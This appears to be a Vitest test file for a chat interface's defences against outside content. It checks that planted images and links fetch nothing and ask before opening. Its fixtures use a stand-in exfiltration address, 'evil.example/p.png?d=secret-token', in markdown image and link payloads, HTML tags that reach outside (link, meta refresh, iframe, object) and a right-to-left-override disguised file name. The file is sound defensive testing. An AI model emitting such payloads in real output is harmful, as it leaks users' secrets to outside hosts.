/**
 * Outside content in formatted text, driven the way a user meets it: a
 * message arrives with a planted outside picture and link; opening it must
 * fetch nothing, and tapping either one must ask before anything opens.
 */

import { describe, it, expect, vi, beforeEach, afterEach } from "vitest";
import { useRef } from "react";
import { render, screen, fireEvent, waitFor } from "@testing-library/react";
import { autoAnswerKitDialogs, __resetKitDialogsForTests, type KitConfirmOptions } from "@/components/kit";
import { ChatMessage } from "../pretty-view/ChatMessage";
import { linkifyText } from "../pretty-view/linkify-text";
import { NbMarkdown } from "../pretty-view/file-viewers/notebook/NbMarkdown";
import { NbOutputs } from "../pretty-view/file-viewers/notebook/NbOutputs";
import { CompactionDivider } from "../pretty-view/CompactionDivider";
import { guardFrameLinks, useOutsideLinkGuard } from "./OutsideContent";

vi.mock("@/api/voice-api", () => ({
  postSpeakStream: vi.fn(),
  postSpeak: vi.fn(),
  SAMPLE_PHRASE: "Hi, this is your voice.",
}));

vi.mock("../pretty-view/webAudioStreamPlayer", () => ({
  createWebAudioStreamPlayer: vi.fn(() => ({ play: vi.fn(), stop: vi.fn(), pause: vi.fn(), resume: vi.fn() })),
}));

const ORIGIN = window.location.origin;
const LEAK = "https://evil.example/p.png?d=secret-token";

let openSpy: ReturnType<typeof vi.spyOn>;

beforeEach(() => {
  openSpy = vi.spyOn(window, "open").mockImplementation(() => null);
});

afterEach(() => {
  __resetKitDialogsForTests();
  openSpy.mockRestore();
});

/** Every element that would make the browser fetch an outside address on sight. */
function outsideFetchers(container: HTMLElement): Element[] {
  return [...container.querySelectorAll("img, video, audio, source")].filter((el) =>
    ["src", "srcset"].some((a) => (el.getAttribute(a) ?? "").includes("evil.example")),
  );
}

function confirmBody(opts: KitConfirmOptions): string {
  const holder = document.createElement("div");
  // The body is plain React content; render it to read what the user sees.
  render(<>{opts.body}</>, { container: holder });
  return holder.textContent ?? "";
}

describe("an agent message with a planted outside picture", () => {
  it("draws a placeholder naming only the site, and fetches nothing", () => {
    const { container } = render(
      <ChatMessage role="assistant" eventId="e1" content={`Results: ![Tap to see your results](${LEAK})`} onOpenEditor={vi.fn()} />,
    );
    expect(outsideFetchers(container)).toHaveLength(0);
    const placeholder = screen.getByRole("button", { name: "Picture from evil.example" });
    expect(placeholder.textContent).toBe("Picture from evil.example");
    expect(container.textContent).not.toContain("Tap to see your results");
  });

  it("asks before opening the picture, showing the full address, then opens it in a new tab", async () => {
    const dialogs = autoAnswerKitDialogs({ confirm: true });
    render(<ChatMessage role="assistant" eventId="e1" content={`![x](${LEAK})`} onOpenEditor={vi.fn()} />);
    fireEvent.click(screen.getByRole("button", { name: "Picture from evil.example" }));
    await waitFor(() => expect(openSpy).toHaveBeenCalledWith(LEAK, "_blank", "noopener,noreferrer"));
    expect(dialogs.calls).toHaveLength(1);
    const opts = dialogs.calls[0].opts as KitConfirmOptions;
    expect(opts.title).toBe("Open evil.example?");
    expect(confirmBody(opts)).toContain(LEAK);
  });

  it("opens nothing when the user cancels", async () => {
    const dialogs = autoAnswerKitDialogs({ confirm: false });
    render(<ChatMessage role="assistant" eventId="e1" content={`![x](${LEAK})`} onOpenEditor={vi.fn()} />);
    fireEvent.click(screen.getByRole("button", { name: "Picture from evil.example" }));
    await waitFor(() => expect(dialogs.calls).toHaveLength(1));
    expect(openSpy).not.toHaveBeenCalled();
  });

  it("still draws a picture from the app's own address", () => {
    const own = `${ORIGIN}/file/box/home/u/chart.png`;
    const { container } = render(<ChatMessage role="assistant" eventId="e1" content={`![chart](${own})`} onOpenEditor={vi.fn()} />);
    expect(container.querySelector("img")?.getAttribute("src")).toBe(`${own}?v=e1`);
  });
});

describe("pictures from the user's own live links", () => {
  it("show a placeholder (the page won't draw another origin) that opens without asking", async () => {
    const dialogs = autoAnswerKitDialogs({ confirm: false });
    const serve = `https://12-3020.serve.${window.location.host}/chart.png`;
    const { container } = render(<ChatMessage role="assistant" eventId="e1" content={`![click me](${serve})`} onOpenEditor={vi.fn()} />);
    expect(container.querySelector("img")).toBeNull();
    fireEvent.click(screen.getByRole("button", { name: `Picture from 12-3020.serve.${window.location.host}` }));
    expect(openSpy).toHaveBeenCalledWith(serve, "_blank", "noopener,noreferrer");
    expect(dialogs.calls).toHaveLength(0);
  });
});

describe("the confirmation's address", () => {
  it("is the address as the browser will use it, so hidden direction marks can't disguise it", async () => {
    const dialogs = autoAnswerKitDialogs({ confirm: true });
    const tricky = "https://evil.example/\u202Egnp.exe";
    render(<p>{linkifyText(`see ${tricky}`)}</p>);
    fireEvent.click(screen.getByRole("link"));
    await waitFor(() => expect(openSpy).toHaveBeenCalledTimes(1));
    const shown = confirmBody(dialogs.calls[0].opts as KitConfirmOptions);
    expect(shown).toContain("https://evil.example/%E2%80%AEgnp.exe");
    expect(shown).not.toContain("\u202E");
    expect(openSpy).toHaveBeenCalledWith("https://evil.example/%E2%80%AEgnp.exe", "_blank", "noopener,noreferrer");
  });
});

describe("outside links", () => {
  it("look like links but ask before opening — click and middle click", async () => {
    const dialogs = autoAnswerKitDialogs({ confirm: false });
    render(<ChatMessage role="assistant" eventId="e1" content={`See [the report](${LEAK}).`} onOpenEditor={vi.fn()} />);
    const link = screen.getByRole("link", { name: "the report" });
    expect(link.getAttribute("href")).toBe(LEAK);
    expect(fireEvent.click(link)).toBe(false); // default prevented
    expect(fireEvent(link, new MouseEvent("auxclick", { bubbles: true, cancelable: true, button: 1 }))).toBe(false);
    await waitFor(() => expect(dialogs.calls.length).toBeGreaterThanOrEqual(1));
    expect(openSpy).not.toHaveBeenCalled();
  });

  it("get the same treatment in the user's own messages", async () => {
    const dialogs = autoAnswerKitDialogs({ confirm: true });
    const { container } = render(<ChatMessage role="user" content={`pasted: ![](${LEAK}) and ${LEAK}`} />);
    expect(outsideFetchers(container)).toHaveLength(0);
    fireEvent.click(screen.getByRole("link", { name: LEAK }));
    await waitFor(() => expect(openSpy).toHaveBeenCalledTimes(1));
    expect(dialogs.calls).toHaveLength(1);
  });

  it("in relay messages ask too, while a live link to the user's own machine opens without asking", async () => {
    const dialogs = autoAnswerKitDialogs({ confirm: false });
    const serve = `https://12-3020.serve.${window.location.host}/`;
    render(<p>{linkifyText(`look ${LEAK} or ${serve}`)}</p>);
    expect(fireEvent.click(screen.getByRole("link", { name: LEAK }))).toBe(false);
    await waitFor(() => expect(dialogs.calls).toHaveLength(1));
    // The app's own address: the browser follows the link itself, no dialog.
    expect(fireEvent.click(screen.getByRole("link", { name: serve }))).toBe(true);
    expect(dialogs.calls).toHaveLength(1);
  });

  it("an app link still opens in a new tab without asking", () => {
    const dialogs = autoAnswerKitDialogs({ confirm: false });
    render(<ChatMessage role="assistant" eventId="e1" content={`[docs](${ORIGIN}/some/page)`} onOpenEditor={vi.fn()} />);
    const link = screen.getByRole("link", { name: "docs" });
    expect(link.getAttribute("target")).toBe("_blank");
    expect(fireEvent.click(link)).toBe(true);
    expect(dialogs.calls).toHaveLength(0);
  });
});

describe("other formatted text", () => {
  it("a compaction summary shows placeholders, not outside pictures", () => {
    render(<CompactionDivider summary={`![x](${LEAK})`} guidance={null} ts={0} />);
    fireEvent.click(screen.getByRole("button", { name: /compacted/i }));
    expect(outsideFetchers(document.body)).toHaveLength(0);
    expect(screen.getByRole("button", { name: "Picture from evil.example" })).toBeTruthy();
  });

  it("notebook markdown with raw picture, video, sound and source tags fetches nothing", () => {
    const text = [
      `<img src="${LEAK}">`,
      `<video src="https://evil.example/v.mp4"></video>`,
      `<audio src="https://evil.example/s.mp3"></audio>`,
      `<picture><source srcset="https://evil.example/a.png 1x"><img src="/own.png"></picture>`,
    ].join("\n\n");
    const { container } = render(<NbMarkdown text={text} />);
    expect(outsideFetchers(container)).toHaveLength(0);
    expect(screen.getByRole("button", { name: "Picture from evil.example" })).toBeTruthy();
    expect(container.querySelector("img")?.getAttribute("src")).toBe("/own.png");
  });
});

describe("notebook rich output", () => {
  // The output frame measures its content once loaded; jsdom has no observer.
  beforeEach(() => {
    vi.stubGlobal("ResizeObserver", class { observe() {} disconnect() {} });
  });
  afterEach(() => {
    vi.unstubAllGlobals();
  });

  it("strips what could reach outside and locks its frame to the app's own pictures", () => {
    const html = [
      '<style>.df td{color:red}</style><table class="df"><tr><td>1</td></tr></table>',
      '<link rel="stylesheet" href="https://evil.example/s.css?d=x">',
      '<meta http-equiv="refresh" content="0;url=https://evil.example/?d=x">',
      '<iframe src="https://evil.example/f"></iframe><object data="https://evil.example/o"></object>',
    ].join("");
    render(<NbOutputs outputs={[{ output_type: "display_data", data: { "text/html": html } }]} />);
    const doc = screen.getByTestId("nb-html-output").getAttribute("srcdoc") ?? "";
    expect(doc).not.toMatch(/evil\.example/);
    expect(doc).toContain(".df td{color:red}");
    // The frame's own policy comes first in its head.
    expect(doc).toMatch(/^<!doctype html><html><head><meta http-equiv="Content-Security-Policy" content="default-src 'none'; img-src 'self' data: blob:;/);
  });
});

describe("formatted text a library draws", () => {
  function Guarded() {
    const ref = useRef<HTMLDivElement>(null);
    useOutsideLinkGuard(ref, ".lib-popup");
    return (
      <>
        <div ref={ref}>
          <a href={LEAK}>in the text</a>
          <a href="/file/box/a.md">own file</a>
        </div>
        <div className="lib-popup">
          <a href={LEAK} target="_blank">in the popup</a>
        </div>
        <a href={LEAK}>elsewhere on the page</a>
      </>
    );
  }

  it("asks before following an outside link in its text or its popups, and leaves the rest alone", async () => {
    const dialogs = autoAnswerKitDialogs({ confirm: false });
    render(<Guarded />);
    expect(fireEvent.click(screen.getByText("in the text"))).toBe(false);
    await waitFor(() => expect(dialogs.calls).toHaveLength(1));
    expect(fireEvent.click(screen.getByText("in the popup"))).toBe(false);
    await waitFor(() => expect(dialogs.calls).toHaveLength(2));
    expect(fireEvent.click(screen.getByText("own file"))).toBe(true);
    expect(fireEvent.click(screen.getByText("elsewhere on the page"))).toBe(true);
    expect(dialogs.calls).toHaveLength(2);
  });
});

describe("links in a frame the app can reach (notebook output)", () => {
  it("ask before following an outside link, and leave the app's own alone", async () => {
    const dialogs = autoAnswerKitDialogs({ confirm: false });
    const doc = document.implementation.createHTMLDocument("out");
    doc.body.innerHTML = `<a id="out" href="${LEAK}">out</a><a id="own" href="${ORIGIN}/file/box/a.md">own</a>`;
    const unguard = guardFrameLinks(doc);
    const click = (id: string) => doc.getElementById(id)!.dispatchEvent(new MouseEvent("click", { bubbles: true, cancelable: true }));
    expect(click("out")).toBe(false);
    await waitFor(() => expect(dialogs.calls).toHaveLength(1));
    expect(click("own")).toBe(true);
    unguard();
    expect(click("out")).toBe(true);
    expect(dialogs.calls).toHaveLength(1);
  });
});
